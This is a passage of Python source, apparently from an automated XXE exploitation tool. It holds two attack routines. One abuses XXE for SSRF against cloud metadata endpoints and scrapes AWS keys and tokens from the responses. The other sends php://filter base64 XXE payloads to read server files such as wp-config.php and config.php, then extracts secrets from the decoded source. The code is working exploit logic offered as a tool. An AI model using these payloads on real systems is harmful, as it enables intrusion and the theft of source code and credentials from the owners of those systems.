                # Check for metadata indicators
                hit = False
                for c in canaries:
                    if c in body:
                        hit = True
                        break

                if hit:
                    # Extract secrets (AWS keys, tokens, etc.)
                    secrets = []
                    for rx in self._SECRET_PATTERNS:
                        for m in rx.finditer(body):
                            secrets.append(m.group(0)[:100])

                    logger.success(
                        f"[XXE][SSRF] Cloud metadata via XXE: {name} from {url}"
                    )
                    results.append(XXEResult(
                        url=url,
                        vulnerable=True,
                        technique=f"SSRF-via-XXE: {name}",
                        payload_used=xml_payload[:200],
                        exfiltrated=body[:500],
                        confidence=0.95,
                        injection_point=finding.injection_point,
                        files_read=[meta_url],
                        secrets_found=list(dict.fromkeys(secrets))[:20],
                        severity="critical",
                    ))

            except asyncio.TimeoutError:
                continue
            except Exception as exc:
                logger.debug(f"[XXE][SSRF] {name} error: {exc}")

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v2.0 PHP FILTER CHAIN (SOURCE CODE EXTRACTION)
    # ═══════════════════════════════════════════════════════════════

    # PHP source files to try extracting
    _PHP_SOURCE_TARGETS = [
        "/var/www/html/index.php",
        "/var/www/html/config.php",
        "/var/www/html/wp-config.php",
        "/var/www/html/includes/config.php",
        "/var/www/html/.htaccess",
        "/var/www/html/application/config/database.php",
        "/var/www/html/app/config/parameters.yml",
        "/var/www/html/vendor/autoload.php",
    ]

    async def _php_filter_chain(
        self, url: str, session: aiohttp.ClientSession, finding: XXEResult,
    ) -> List[XXEResult]:
        """Extract PHP source code via php://filter/convert.base64-encode.

        This bypasses XML parsing errors caused by PHP code (<?php tags
        would break the XML parser), by encoding the output as base64.
        """
        results: List[XXEResult] = []

        for php_path in self._PHP_SOURCE_TARGETS:
            try:
                xml_payload = (
                    f'<?xml version="1.0" encoding="UTF-8"?>'
                    f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM '
                    f'"php://filter/convert.base64-encode/resource={php_path}">]>'
                    f'<root><data>&xxe;</data></root>'
                )

                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Type": "application/xml",
                    "Accept": "*/*",
                }

                async with self.semaphore:
                    async with session.post(
                        url, data=xml_payload, headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ) as resp:
                        body = await resp.text(errors="ignore")

                if not body:
                    continue

                # Look for base64 content in response
                b64_match = re.search(r'[A-Za-z0-9+/]{40,}={0,2}', body)
                if not b64_match:
                    continue

                try:
                    decoded = base64.b64decode(b64_match.group()).decode('utf-8', errors='ignore')
                except Exception:
                    continue

                # Verify it looks like PHP source
                php_indicators = ["<?php", "<?=", "function ", "class ", "$_", "require", "include"]
                is_php = any(ind in decoded for ind in php_indicators)

                if is_php or len(decoded) > 100:
                    # Extract secrets from source code
                    secrets = []
                    for rx in self._SECRET_PATTERNS:
                        for m in rx.finditer(decoded):
                            secrets.append(m.group(0)[:100])

                    logger.success(
                        f"[XXE][PHPFilter] Extracted source: {php_path} "
                        f"({len(decoded)} bytes) from {url}"
                    )
                    results.append(XXEResult(
                        url=url,
                        vulnerable=True,
                        technique=f"PHP-filter: {php_path}",
                        payload_used=xml_payload[:200],
                        exfiltrated=decoded[:500],
                        confidence=0.95,
                        injection_point=finding.injection_point,
                        files_read=[php_path],
                        secrets_found=list(dict.fromkeys(secrets))[:20],
                        severity="critical",
                    ))

            except asyncio.TimeoutError:
                continue
            except Exception as exc:
                logger.debug(f"[XXE][PHPFilter] {php_path} error: {exc}")

        return results